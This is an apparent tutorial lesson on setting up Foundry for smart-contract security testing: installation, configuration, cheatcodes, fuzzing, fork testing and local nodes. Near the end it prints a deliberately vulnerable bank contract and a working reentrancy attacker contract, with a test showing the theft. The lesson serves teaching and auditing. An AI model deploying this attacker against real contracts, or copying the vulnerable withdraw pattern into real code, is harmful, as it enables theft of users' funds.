---
layout: lesson
title: "Setting Up Foundry"
lesson_id: "l3-1"
lesson_slug: "setting-up-foundry"
chapter_id: 3
lesson_order: 1
level: intermediate
time: "45 min"
---

<p><strong>Foundry</strong> is the industry-standard toolkit for smart contract development and security testing. Written in Rust, it is 10-100x faster than JavaScript-based alternatives. More importantly for security work: you write exploits as Solidity test cases, enabling you to test vulnerabilities with the full expressiveness of Solidity itself. Think of Foundry as your Burp Suite for smart contracts — precise, scriptable, and professional.</p>

<h2>Why Foundry Over Hardhat?</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Feature</th><th>Foundry</th><th>Hardhat</th></tr>
  </thead>
  <tbody>
    <tr><td>Test language</td><td>Solidity</td><td>JavaScript/TypeScript</td></tr>
    <tr><td>Compilation speed</td><td>Seconds (Rust)</td><td>Minutes (JS)</td></tr>
    <tr><td>Fuzz testing</td><td>Built-in, 1000s of runs/sec</td><td>Plugin required, slower</td></tr>
    <tr><td>Cheatcodes</td><td>Rich set (prank, warp, deal, etc.)</td><td>Limited</td></tr>
    <tr><td>Mainnet forking</td><td>Native, fast</td><td>Supported but slower</td></tr>
    <tr><td>Stack traces</td><td>Excellent (Solidity-level)</td><td>Good</td></tr>
    <tr><td>Gas reports</td><td>Built-in, detailed</td><td>Plugin required</td></tr>
    <tr><td>Script deployment</td><td>forge script (Solidity)</td><td>deploy.js (JS)</td></tr>
    <tr><td>Learning curve</td><td>Lower for Solidity devs</td><td>Lower for JS devs</td></tr>
    <tr><td>Industry adoption</td><td>Now dominant for auditors</td><td>Common in older projects</td></tr>
  </tbody>
</table>

<h2>Installation</h2>

<div class="example">
  <div class="example-header">&#x1F4BB; Install Foundry (macOS/Linux)</div>
  <div class="example-code"><code><span class="code-comment"># Install foundryup (the version manager)</span>
curl -L https://foundry.paradigm.xyz | bash

<span class="code-comment"># Reload your shell (or open a new terminal)</span>
source ~/.bashrc    <span class="code-comment"># or ~/.zshrc on macOS</span>

<span class="code-comment"># Install the latest Foundry tools</span>
foundryup

<span class="code-comment"># Verify installation</span>
forge --version     <span class="code-comment"># e.g., forge 0.2.0 (abc1234 2024-01-01)</span>
cast --version      <span class="code-comment"># cast 0.2.0 ...</span>
anvil --version     <span class="code-comment"># anvil 0.2.0 ...</span>

<span class="code-comment"># Update to latest anytime:</span>
foundryup</code></div>
</div>

<div class="note tip">
  <div class="note-title">&#x1F4A1; Windows Users</div>
  <p>Foundry works best on Linux/macOS. On Windows, use WSL2 (Windows Subsystem for Linux) with Ubuntu. Install WSL2 first via <code>wsl --install</code> in PowerShell, then run the Foundry installation inside the WSL terminal.</p>
</div>

<h2>Project Structure</h2>

<div class="example">
  <div class="example-header">&#x1F4C1; Standard Foundry Project Layout</div>
  <div class="example-code"><code><span class="code-comment"># Create a new Foundry project:</span>
forge init my-audit-project
cd my-audit-project

<span class="code-comment"># Project structure:</span>
my-audit-project/
├── src/                    <span class="code-comment"># Your Solidity source files</span>
│   └── Counter.sol         <span class="code-comment"># Example contract</span>
├── test/                   <span class="code-comment"># Test files (must end in .t.sol)</span>
│   └── Counter.t.sol       <span class="code-comment"># Example test</span>
├── script/                 <span class="code-comment"># Deployment scripts (.s.sol)</span>
│   └── Counter.s.sol
├── lib/                    <span class="code-comment"># Dependencies (git submodules)</span>
│   └── forge-std/          <span class="code-comment"># Foundry standard library</span>
├── out/                    <span class="code-comment"># Compiled artifacts (auto-generated)</span>
├── cache/                  <span class="code-comment"># Build cache (auto-generated)</span>
└── foundry.toml            <span class="code-comment"># Configuration file</span>

<span class="code-comment"># Install OpenZeppelin as a dependency:</span>
forge install OpenZeppelin/openzeppelin-contracts

<span class="code-comment"># Remap it in foundry.toml or remappings.txt:</span>
<span class="code-comment"># @openzeppelin/=lib/openzeppelin-contracts/</span></code></div>
</div>

<h2>foundry.toml — Configuration Reference</h2>

<div class="example">
  <div class="example-header">&#x2699;&#xFE0F; foundry.toml — All Key Options</div>
  <div class="example-code"><code><span class="code-comment">[profile.default]</span>
src = <span class="code-string">"src"</span>               <span class="code-comment"># Source directory</span>
out = <span class="code-string">"out"</span>               <span class="code-comment"># Compiled artifacts output</span>
libs = [<span class="code-string">"lib"</span>]            <span class="code-comment"># Library directories</span>
test = <span class="code-string">"test"</span>             <span class="code-comment"># Test directory</span>

<span class="code-comment"># Solidity version:</span>
solc_version = <span class="code-string">"0.8.20"</span>  <span class="code-comment"># Pin exact compiler version</span>

<span class="code-comment"># Optimizer settings (must match production!):</span>
optimizer = true           <span class="code-comment"># Enable optimizer</span>
optimizer_runs = <span class="code-number">200</span>       <span class="code-comment"># Higher = more gas optimized, bigger bytecode</span>

<span class="code-comment"># Fuzz testing settings:</span>
[fuzz]
runs = <span class="code-number">1000</span>               <span class="code-comment"># Number of fuzz inputs to generate per test</span>
max_test_rejects = <span class="code-number">65536</span>  <span class="code-comment"># Max rejected inputs before giving up</span>
seed = <span class="code-string">"0xdeadbeef"</span>       <span class="code-comment"># Reproducible fuzz runs</span>

<span class="code-comment"># Mainnet fork settings:</span>
[rpc_endpoints]
mainnet = <span class="code-string">"${MAINNET_RPC_URL}"</span>     <span class="code-comment"># From .env file</span>
sepolia = <span class="code-string">"${SEPOLIA_RPC_URL}"</span>     <span class="code-comment"># Testnet</span>

<span class="code-comment"># Etherscan for contract verification:</span>
[etherscan]
mainnet = { key = <span class="code-string">"${ETHERSCAN_KEY}"</span> }

<span class="code-comment"># Invariant testing settings:</span>
[invariant]
runs = <span class="code-number">256</span>
depth = <span class="code-number">128</span>               <span class="code-comment"># Max calls per run</span></code></div>
</div>

<h2>Your First Test — Structure and Conventions</h2>

<div class="example">
  <div class="example-header">&#x1F9EA; Writing Your First Foundry Test</div>
  <div class="example-code"><code><span class="code-comment">// SPDX-License-Identifier: MIT</span>
<span class="code-keyword">pragma solidity</span> ^<span class="code-number">0.8.20</span>;

<span class="code-keyword">import</span> <span class="code-string">"forge-std/Test.sol"</span>;         <span class="code-comment">// Foundry test base</span>
<span class="code-keyword">import</span> <span class="code-string">"../src/SimpleBank.sol"</span>;      <span class="code-comment">// Contract under test</span>

<span class="code-comment">// Test contract MUST inherit from Test</span>
<span class="code-keyword">contract</span> <span class="code-function">SimpleBankTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    SimpleBank bank;
    <span class="code-keyword">address</span> alice = <span class="code-function">makeAddr</span>(<span class="code-string">"alice"</span>);   <span class="code-comment">// Creates deterministic test address</span>
    <span class="code-keyword">address</span> bob   = <span class="code-function">makeAddr</span>(<span class="code-string">"bob"</span>);

    <span class="code-comment">// setUp() runs BEFORE each test function</span>
    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        bank = <span class="code-keyword">new</span> <span class="code-function">SimpleBank</span>();
        <span class="code-function">vm.deal</span>(alice, <span class="code-number">10</span> ether);  <span class="code-comment">// Give Alice 10 ETH</span>
        <span class="code-function">vm.deal</span>(bob, <span class="code-number">5</span> ether);    <span class="code-comment">// Give Bob 5 ETH</span>
    }

    <span class="code-comment">// Test functions MUST start with "test"</span>
    <span class="code-keyword">function</span> <span class="code-function">test_Deposit</span>() <span class="code-keyword">public</span> {
        <span class="code-function">vm.prank</span>(alice);            <span class="code-comment">// Next call will be from alice</span>
        bank.<span class="code-function">deposit</span>{value: <span class="code-number">1</span> ether}();

        <span class="code-comment">// Assertion using forge-std's assertEq</span>
        <span class="code-function">assertEq</span>(bank.<span class="code-function">getBalance</span>(alice), <span class="code-number">1</span> ether);
    }

    <span class="code-keyword">function</span> <span class="code-function">test_Withdraw</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// Deposit first</span>
        <span class="code-function">vm.prank</span>(alice);
        bank.<span class="code-function">deposit</span>{value: <span class="code-number">2</span> ether}();

        <span class="code-comment">// Then withdraw</span>
        <span class="code-keyword">uint256</span> balanceBefore = alice.balance;
        <span class="code-function">vm.prank</span>(alice);
        bank.<span class="code-function">withdraw</span>(<span class="code-number">1</span> ether);

        <span class="code-function">assertEq</span>(alice.balance, balanceBefore + <span class="code-number">1</span> ether);
        <span class="code-function">assertEq</span>(bank.<span class="code-function">getBalance</span>(alice), <span class="code-number">1</span> ether);
    }

    <span class="code-comment">// Test that a revert happens (for negative testing)</span>
    <span class="code-keyword">function</span> <span class="code-function">test_RevertOnInsufficientBalance</span>() <span class="code-keyword">public</span> {
        <span class="code-function">vm.expectRevert</span>(<span class="code-string">"Insufficient balance"</span>);  <span class="code-comment">// Expect this revert</span>
        <span class="code-function">vm.prank</span>(alice);
        bank.<span class="code-function">withdraw</span>(<span class="code-number">100</span> ether);  <span class="code-comment">// Alice has 0, this should revert</span>
    }
}</code></div>
</div>

<h2>Cheatcodes Deep Dive</h2>

<p>Cheatcodes are the superpower of Foundry. They let your tests manipulate the EVM state in ways that would be impossible in production:</p>

<div class="example">
  <div class="example-header">&#x1F3B0; Essential Cheatcodes for Security Testing</div>
  <div class="example-code"><code><span class="code-comment">// ──────────────────────────────────────────────
// IDENTITY / CALLER MANIPULATION
// ──────────────────────────────────────────────</span>

vm.prank(address who);
<span class="code-comment">// Next call ONLY will be from 'who'</span>
<span class="code-function">vm.prank</span>(alice);
target.<span class="code-function">adminFunction</span>();  <span class="code-comment">// Executes as alice</span>

vm.startPrank(address who);
vm.stopPrank();
<span class="code-comment">// ALL calls between start and stop are from 'who'</span>
<span class="code-function">vm.startPrank</span>(alice);
target.<span class="code-function">stepOne</span>();
target.<span class="code-function">stepTwo</span>();
<span class="code-function">vm.stopPrank</span>();

<span class="code-comment">// ──────────────────────────────────────────────
// ETH / TOKEN BALANCE MANIPULATION
// ──────────────────────────────────────────────</span>

vm.deal(address who, uint256 amount);
<span class="code-comment">// Set ETH balance of any address (including whales!)</span>
<span class="code-function">vm.deal</span>(address(this), 1000 ether);

<span class="code-comment">// ──────────────────────────────────────────────
// TIME AND BLOCK MANIPULATION
// ──────────────────────────────────────────────</span>

vm.warp(uint256 timestamp);
<span class="code-comment">// Set block.timestamp to any value</span>
<span class="code-function">vm.warp</span>(block.timestamp + 30 days);  <span class="code-comment">// Fast-forward 30 days</span>

vm.roll(uint256 blockNumber);
<span class="code-comment">// Set block.number</span>
<span class="code-function">vm.roll</span>(block.number + 100);  <span class="code-comment">// Advance 100 blocks</span>

<span class="code-comment">// ──────────────────────────────────────────────
// REVERT TESTING
// ──────────────────────────────────────────────</span>

<span class="code-function">vm.expectRevert</span>();                         <span class="code-comment">// Expect any revert</span>
<span class="code-function">vm.expectRevert</span>(<span class="code-string">"Error message"</span>);         <span class="code-comment">// Expect specific string</span>
<span class="code-function">vm.expectRevert</span>(MyError.selector);         <span class="code-comment">// Expect custom error</span>

<span class="code-comment">// ──────────────────────────────────────────────
// STATE MANIPULATION
// ──────────────────────────────────────────────</span>

vm.store(address target, bytes32 slot, bytes32 value);
<span class="code-comment">// Directly write to any storage slot — bypass all checks!</span>
<span class="code-comment">// Useful for setting "private" variables in tests</span>
<span class="code-keyword">bytes32</span> slot0 = <span class="code-keyword">bytes32</span>(<span class="code-keyword">uint256</span>(<span class="code-number">0</span>));  <span class="code-comment">// First storage slot</span>
<span class="code-function">vm.store</span>(<span class="code-keyword">address</span>(myContract), slot0, <span class="code-keyword">bytes32</span>(<span class="code-keyword">uint256</span>(<span class="code-number">999</span>)));

vm.load(address target, bytes32 slot);
<span class="code-comment">// Read any storage slot directly</span>

<span class="code-comment">// ──────────────────────────────────────────────
// DEBUGGING AND LABELING
// ──────────────────────────────────────────────</span>

<span class="code-function">vm.label</span>(address(myContract), <span class="code-string">"MyContract"</span>);
<span class="code-comment">// Give an address a human-readable label in stack traces</span>

console.log(<span class="code-string">"Value:"</span>, someUint);
<span class="code-comment">// Print to terminal during tests (forge-std/console.sol)</span></code></div>
</div>

<h2>Fuzz Testing — Automated Vulnerability Discovery</h2>

<p>Fuzz testing automatically generates thousands of random inputs to find edge cases your manual tests miss. In security auditing, this is invaluable for finding integer overflow, precision loss, and invariant violations.</p>

<div class="example">
  <div class="example-header">&#x1F3AF; Writing Fuzz Tests</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">FuzzTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    SimpleBank bank;

    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        bank = <span class="code-keyword">new</span> <span class="code-function">SimpleBank</span>();
    }

    <span class="code-comment">// Fuzz test: Foundry generates random 'amount' values</span>
    <span class="code-comment">// Try 1000 different amounts (configurable in foundry.toml)</span>
    <span class="code-keyword">function</span> <span class="code-function">testFuzz_DepositWithdraw</span>(<span class="code-keyword">uint256</span> amount) <span class="code-keyword">public</span> {
        <span class="code-comment">// Constrain the input to reasonable bounds</span>
        amount = <span class="code-function">bound</span>(amount, <span class="code-number">1</span>, <span class="code-number">100</span> ether);

        <span class="code-keyword">address</span> user = <span class="code-function">makeAddr</span>(<span class="code-string">"user"</span>);
        <span class="code-function">vm.deal</span>(user, amount);

        <span class="code-function">vm.prank</span>(user);
        bank.<span class="code-function">deposit</span>{value: amount}();

        <span class="code-function">assertEq</span>(bank.<span class="code-function">getBalance</span>(user), amount, <span class="code-string">"Balance after deposit wrong"</span>);

        <span class="code-function">vm.prank</span>(user);
        bank.<span class="code-function">withdraw</span>(amount);

        <span class="code-function">assertEq</span>(bank.<span class="code-function">getBalance</span>(user), <span class="code-number">0</span>, <span class="code-string">"Balance after withdraw wrong"</span>);
        <span class="code-function">assertEq</span>(user.balance, amount, <span class="code-string">"ETH not returned"</span>);
    }

    <span class="code-comment">// Invariant: Contract balance should always equal sum of all user balances
    // Foundry's invariant testing runs random call sequences and checks this</span>
    <span class="code-keyword">function</span> <span class="code-function">invariant_SolvencyCheck</span>() <span class="code-keyword">public view</span> {
        <span class="code-comment">// This should NEVER be violated</span>
        <span class="code-comment">// assertGe(address(bank).balance, totalDeposited);</span>
    }
}</code></div>
</div>

<h2>Fork Testing — Test Against Real Deployed Contracts</h2>

<div class="example">
  <div class="example-header">&#x1F374; Mainnet Fork — Test With Real DeFi State</div>
  <div class="example-code"><code><span class="code-comment">// .env file (never commit this!)
// MAINNET_RPC_URL=https://eth-mainnet.g.alchemy.com/v2/YOUR_KEY</span>

<span class="code-keyword">contract</span> <span class="code-function">ForkTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    <span class="code-comment">// Real Uniswap V2 router on mainnet</span>
    <span class="code-keyword">address constant</span> UNISWAP_V2 = <span class="code-number">0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D</span>;
    <span class="code-keyword">address constant</span> USDC = <span class="code-number">0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48</span>;
    <span class="code-keyword">address constant</span> WETH = <span class="code-number">0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2</span>;

    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// Fork mainnet at the latest block</span>
        <span class="code-function">vm.createSelectFork</span>(<span class="code-function">vm.envString</span>(<span class="code-string">"MAINNET_RPC_URL"</span>));

        <span class="code-comment">// Or fork at a specific block (for reproducibility):</span>
        <span class="code-function">vm.createSelectFork</span>(<span class="code-function">vm.envString</span>(<span class="code-string">"MAINNET_RPC_URL"</span>), <span class="code-number">19000000</span>);
    }

    <span class="code-keyword">function</span> <span class="code-function">test_SwapOnUniswap</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// Impersonate a whale with lots of USDC</span>
        <span class="code-keyword">address</span> whale = <span class="code-number">0x37305B1cD40574E4C5Ce33f8e8306Be057fD7341</span>;
        <span class="code-function">vm.startPrank</span>(whale);

        <span class="code-comment">// Now interact with real Uniswap with real USDC
        // This is incredibly powerful for testing DeFi exploits!</span>
        IERC20(USDC).<span class="code-function">approve</span>(UNISWAP_V2, type(<span class="code-keyword">uint256</span>).max);

        <span class="code-function">vm.stopPrank</span>();
    }
}

<span class="code-comment"># Run fork test from command line:</span>
forge test --fork-url $MAINNET_RPC_URL --match-test test_SwapOnUniswap -vvvv</code></div>
</div>

<h2>The cast CLI — Interact With Blockchain</h2>

<div class="example">
  <div class="example-header">&#x1F527; cast — Essential Commands</div>
  <div class="example-code"><code><span class="code-comment"># Read contract state</span>
cast call 0xContractAddr "balanceOf(address)(uint256)" 0xUserAddr

<span class="code-comment"># Get ETH balance</span>
cast balance 0xAddress

<span class="code-comment"># Get contract bytecode</span>
cast code 0xContractAddr

<span class="code-comment"># Decode calldata</span>
cast 4byte-decode 0xa9059cbb000000000000000000000000...

<span class="code-comment"># Compute function selector</span>
cast sig "transfer(address,uint256)"    <span class="code-comment"># → 0xa9059cbb</span>

<span class="code-comment"># Convert units</span>
cast to-wei 1.5 ether                   <span class="code-comment"># → 1500000000000000000</span>
cast from-wei 1500000000000000000       <span class="code-comment"># → 1.500000000000000000</span>

<span class="code-comment"># Compute keccak256 hash</span>
cast keccak "MINTER_ROLE"

<span class="code-comment"># Read storage slot directly</span>
cast storage 0xContractAddr 0          <span class="code-comment"># Read slot 0</span>

<span class="code-comment"># Get transaction details</span>
cast tx 0xTxHash

<span class="code-comment"># Get block details</span>
cast block latest</code></div>
</div>

<h2>Anvil — Local Testnet</h2>

<div class="example">
  <div class="example-header">&#x26CF;&#xFE0F; anvil — Local Ethereum Node</div>
  <div class="example-code"><code><span class="code-comment"># Start local node with default settings (10 pre-funded accounts, 10000 ETH each)</span>
anvil

<span class="code-comment"># Output includes:</span>
<span class="code-comment"># Private Keys:</span>
<span class="code-comment"># (0) 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80</span>
<span class="code-comment"># Addresses:</span>
<span class="code-comment"># (0) 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266</span>

<span class="code-comment"># Fork mainnet locally (work with real contract state, but run locally):</span>
anvil --fork-url $MAINNET_RPC_URL

<span class="code-comment"># Fork at specific block for reproducible tests:</span>
anvil --fork-url $MAINNET_RPC_URL --fork-block-number 19000000

<span class="code-comment"># Custom settings:</span>
anvil --accounts 20 --balance 100000 --block-time 2

<span class="code-comment"># Connect MetaMask to local anvil:</span>
<span class="code-comment"># Network: localhost:8545, Chain ID: 31337</span></code></div>
</div>

<h2>Complete Security Testing Example</h2>

<p>Here is the full workflow for finding and proving a vulnerability: write the vulnerable contract, write the exploit test, then write the fixed contract and confirm the fix works:</p>

<div class="example">
  <div class="example-header">&#x1F6E1;&#xFE0F; Full Security Test: Reentrancy Exploit + Fix</div>
  <div class="example-code"><code><span class="code-comment">// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";</span>

<span class="code-comment">// ── Vulnerable contract ──</span>
<span class="code-keyword">contract</span> <span class="code-function">VulnerableBank</span> {
    <span class="code-keyword">mapping</span>(<span class="code-keyword">address</span> =&gt; <span class="code-keyword">uint256</span>) <span class="code-keyword">public</span> balances;

    <span class="code-keyword">function</span> <span class="code-function">deposit</span>() <span class="code-keyword">external payable</span> { balances[msg.sender] += msg.value; }

    <span class="code-keyword">function</span> <span class="code-function">withdraw</span>() <span class="code-keyword">external</span> {
        <span class="code-keyword">uint256</span> bal = balances[msg.sender];
        <span class="code-keyword">require</span>(bal &gt; <span class="code-number">0</span>);
        (<span class="code-keyword">bool</span> ok,) = msg.sender.<span class="code-function">call</span>{value: bal}(<span class="code-string">""</span>);  <span class="code-comment">// VULNERABLE: state not updated yet</span>
        <span class="code-keyword">require</span>(ok);
        balances[msg.sender] = <span class="code-number">0</span>;                       <span class="code-comment">// Too late! Reentered already</span>
    }
}

<span class="code-comment">// ── Attacker contract ──</span>
<span class="code-keyword">contract</span> <span class="code-function">Attacker</span> {
    <span class="code-function">VulnerableBank</span> target;
    <span class="code-keyword">uint256</span> <span class="code-keyword">public</span> stolenAmount;

    <span class="code-keyword">constructor</span>(<span class="code-keyword">address</span> _target) { target = <span class="code-function">VulnerableBank</span>(_target); }

    <span class="code-keyword">function</span> <span class="code-function">attack</span>() <span class="code-keyword">external payable</span> {
        target.<span class="code-function">deposit</span>{value: msg.value}();
        target.<span class="code-function">withdraw</span>();
        stolenAmount = <span class="code-keyword">address</span>(<span class="code-keyword">this</span>).balance;
    }

    <span class="code-keyword">receive</span>() <span class="code-keyword">external payable</span> {
        <span class="code-keyword">if</span> (<span class="code-keyword">address</span>(target).balance &gt;= <span class="code-number">1</span> ether) {
            target.<span class="code-function">withdraw</span>();  <span class="code-comment">// Reenter!</span>
        }
    }
}

<span class="code-comment">// ── Test ──</span>
<span class="code-keyword">contract</span> <span class="code-function">ReentrancyTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    <span class="code-keyword">function</span> <span class="code-function">test_ReentrancyExploit</span>() <span class="code-keyword">public</span> {
        <span class="code-function">VulnerableBank</span> bank = <span class="code-keyword">new</span> <span class="code-function">VulnerableBank</span>();

        <span class="code-comment">// Victims deposit 10 ETH total</span>
        <span class="code-keyword">address</span> victim = <span class="code-function">makeAddr</span>(<span class="code-string">"victim"</span>);
        <span class="code-function">vm.deal</span>(victim, <span class="code-number">10</span> ether);
        <span class="code-function">vm.prank</span>(victim);
        bank.<span class="code-function">deposit</span>{value: <span class="code-number">10</span> ether}();

        <span class="code-comment">// Attacker has only 1 ETH</span>
        <span class="code-keyword">address</span> attackerEOA = <span class="code-function">makeAddr</span>(<span class="code-string">"attacker"</span>);
        <span class="code-function">vm.deal</span>(attackerEOA, <span class="code-number">1</span> ether);
        <span class="code-function">vm.prank</span>(attackerEOA);
        <span class="code-function">Attacker</span> atk = <span class="code-keyword">new</span> <span class="code-function">Attacker</span>(<span class="code-keyword">address</span>(bank));

        <span class="code-function">vm.prank</span>(attackerEOA);
        atk.<span class="code-function">attack</span>{value: <span class="code-number">1</span> ether}();

        <span class="code-comment">// Attacker stole MORE than they put in!</span>
        <span class="code-function">assertGt</span>(atk.stolenAmount(), <span class="code-number">1</span> ether, <span class="code-string">"Exploit should steal ETH"</span>);
        console.log(<span class="code-string">"Stolen:"</span>, atk.stolenAmount() / <span class="code-number">1</span> ether, <span class="code-string">"ETH"</span>);
    }
}

<span class="code-comment"># Run with full trace:</span>
<span class="code-comment"># forge test --match-test test_ReentrancyExploit -vvvv</span></code></div>
</div>

<h2>Running Tests — Command Reference</h2>

<div class="example tryit">
  <div class="example-header">&#x270F;&#xFE0F; Try It — Essential forge Commands</div>
  <div class="example-code"><code><span class="code-comment"># Build all contracts:</span>
forge build

<span class="code-comment"># Run all tests:</span>
forge test

<span class="code-comment"># Run tests with gas report:</span>
forge test --gas-report

<span class="code-comment"># Run specific test file:</span>
forge test --match-path test/SimpleBank.t.sol

<span class="code-comment"># Run specific test function:</span>
forge test --match-test test_ReentrancyExploit

<span class="code-comment"># Verbose output (shows logs and traces on failure):</span>
forge test -v      <span class="code-comment"># Failed tests only</span>
forge test -vv     <span class="code-comment"># + logs</span>
forge test -vvv    <span class="code-comment"># + stack traces</span>
forge test -vvvv   <span class="code-comment"># + calldata (maximum verbosity)</span>

<span class="code-comment"># Fork test:</span>
forge test --fork-url $MAINNET_RPC_URL

<span class="code-comment"># Fuzz with more runs:</span>
forge test --fuzz-runs 10000</code></div>
</div>

<h2>Common Mistakes Section</h2>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; Mistake #1: Not Using vm.startPrank / vm.stopPrank</div>
  <p><code>vm.prank()</code> only affects the NEXT call. If your setup requires multiple calls as the same user, use <code>vm.startPrank(alice)</code> ... <code>vm.stopPrank()</code> to wrap a block. Forgetting this is the most common beginner mistake in Foundry tests — the second call in a sequence unexpectedly comes from the test contract's own address.</p>
</div>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; Mistake #2: Not Pinning Fork Block Number</div>
  <p>When fork testing, always pin to a specific block number: <code>vm.createSelectFork(rpcUrl, blockNumber)</code>. Without this, your test runs against the current live blockchain state, which changes over time. Tests will become non-reproducible and fail unexpectedly when state changes.</p>
</div>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; Mistake #3: Storing RPC URLs in foundry.toml Directly</div>
  <p>Never hardcode API keys or RPC URLs in <code>foundry.toml</code>. Store them in a <code>.env</code> file (which should be in <code>.gitignore</code>) and reference them with environment variable syntax: <code>vm.envString("MAINNET_RPC_URL")</code>. Leaking API keys on GitHub is an immediately exploitable mistake.</p>
</div>

<h2>Summary / Key Takeaways</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Tool</th><th>Purpose</th><th>Key Command</th></tr>
  </thead>
  <tbody>
    <tr><td>forge build</td><td>Compile contracts</td><td><code>forge build</code></td></tr>
    <tr><td>forge test</td><td>Run all tests</td><td><code>forge test -vvvv</code></td></tr>
    <tr><td>forge fuzz</td><td>Auto-generate inputs</td><td>Named testFuzz_*</td></tr>
    <tr><td>forge script</td><td>Deploy/interact</td><td><code>forge script script/Deploy.s.sol</code></td></tr>
    <tr><td>cast call</td><td>Read contract state</td><td><code>cast call addr "fn()(type)"</code></td></tr>
    <tr><td>cast send</td><td>Write transaction</td><td><code>cast send addr "fn()" --value</code></td></tr>
    <tr><td>anvil</td><td>Local testnet</td><td><code>anvil --fork-url $RPC</code></td></tr>
    <tr><td>vm.prank</td><td>Impersonate address</td><td>One call only</td></tr>
    <tr><td>vm.warp</td><td>Manipulate time</td><td>Sets block.timestamp</td></tr>
    <tr><td>vm.deal</td><td>Set ETH balance</td><td>Any amount, any address</td></tr>
  </tbody>
</table>

<div class="resources">
  <a href="https://book.getfoundry.sh/" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4DA;</div>
    <div class="resource-content">
      <div class="resource-type">Official Docs</div>
      <div class="resource-title">The Foundry Book — Complete Reference</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://book.getfoundry.sh/cheatcodes/" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F3B0;</div>
    <div class="resource-content">
      <div class="resource-type">Reference</div>
      <div class="resource-title">Foundry Cheatcodes — Full List</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/foundry-rs/forge-std" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4BB;</div>
    <div class="resource-content">
      <div class="resource-type">GitHub</div>
      <div class="resource-title">forge-std — Standard Library Source</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/PatrickAlphaC/foundry-full-course-f23" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F393;</div>
    <div class="resource-content">
      <div class="resource-type">Course</div>
      <div class="resource-title">Patrick Collins — Foundry Full Course</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://book.getfoundry.sh/forge/fuzz-testing" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F3AF;</div>
    <div class="resource-content">
      <div class="resource-type">Documentation</div>
      <div class="resource-title">Foundry Fuzz Testing Guide</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
</div>
